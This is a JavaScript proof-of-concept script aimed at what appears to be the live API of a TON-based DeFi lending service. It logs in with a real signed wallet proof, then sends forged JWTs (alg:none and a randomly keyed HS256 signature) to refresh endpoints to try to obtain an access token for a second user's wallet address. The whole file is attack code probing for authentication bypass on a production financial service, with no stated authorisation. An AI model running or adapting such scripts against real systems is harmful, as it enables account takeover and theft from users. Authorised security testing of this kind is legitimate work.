import { mnemonicToPrivateKey, sign } from '@ton/crypto';
import { WalletContractV4 } from '@ton/ton';
import { beginCell, storeStateInit } from '@ton/core';
import crypto from 'crypto';
const DOMAIN='app.evaa.finance', api='https://api.evaa.space';
async function mk(seed){const kp=await mnemonicToPrivateKey(Array(24).fill(seed));const w=WalletContractV4.create({workchain:0,publicKey:kp.publicKey});return{kp,addr:w.address,si:beginCell().store(storeStateInit(w.init)).endCell()};}
function msg({workchain,hash,domain,timestamp,payload}){const wc=Buffer.alloc(4);wc.writeInt32BE(workchain);const dl=Buffer.alloc(4);dl.writeUInt32LE(Buffer.from(domain).length);const ts=Buffer.alloc(8);ts.writeBigUInt64LE(BigInt(timestamp));const m=Buffer.concat([Buffer.from('ton-proof-item-v2/'),wc,Buffer.from(hash),dl,Buffer.from(domain),ts,Buffer.from(payload)]);return crypto.createHash('sha256').update(Buffer.concat([Buffer.from([0xff,0xff]),Buffer.from('ton-connect'),crypto.createHash('sha256').update(m).digest()])).digest();}
async function login(w){const {payload}=await (await fetch(`${api}/generate-payload`,{method:'POST'})).json();const ts=Math.floor(Date.now()/1000);const sig=sign(msg({workchain:w.addr.workChain,hash:w.addr.hash,domain:DOMAIN,timestamp:ts,payload}),w.kp.secretKey).toString('base64');const r=await fetch(`${api}/check-proof`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address:w.addr.toString({bounceable:true}),network:'-239',public_key:Buffer.from(w.kp.publicKey).toString('hex'),proof:{timestamp:ts,domain:{lengthBytes:Buffer.from(DOMAIN).length,value:DOMAIN},signature:sig,payload,state_init:w.si.toBoc().toString('base64')}})});return await r.json();}
const b64u=o=>Buffer.from(typeof o==='string'?o:JSON.stringify(o)).toString('base64url');
const A=await mk('abandon'),B=await mk('ability');
const a=A.addr.toString({bounceable:true}), b=B.addr.toString({bounceable:true});
const {token,refreshToken}=await login(A);
const now=Math.floor(Date.now()/1000);
const payloadB={exp:now+3600,address:b,type:'access',isMultisig:false,iat:now};
const noneTok=b64u({alg:'none',typ:'JWT'})+'.'+b64u(payloadB)+'.';
const h=b64u({alg:'HS256',typ:'JWT'}),p=b64u(payloadB);
const randTok=h+'.'+p+'.'+crypto.createHmac('sha256','nope').update(h+'.'+p).digest('base64url');
async function ref(tok,label,path='/refresh '){const r=await fetch(api+path,{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+tok}});const t=await r.text();let who='';try{const j=JSON.parse(t);if(j.token){const pl=JSON.parse(Buffer.from(j.token.split('.')[1],'base64url'));who=' -> token.address='+pl.address;}}catch{}console.log(label.padEnd(30),r.status,who,t.slice(0,90));}
await ref(refreshToken,'valid refresh A');
await ref(token,'access token A');
await ref(noneTok,'FORGED alg:none B');
await ref(randTok,'FORGED hs256-random B');
console.log('--- try /refresh (no trailing space)');
await ref(refreshToken,'valid refresh A','/refresh');
await ref(noneTok,'FORGED alg:none B','/refresh');
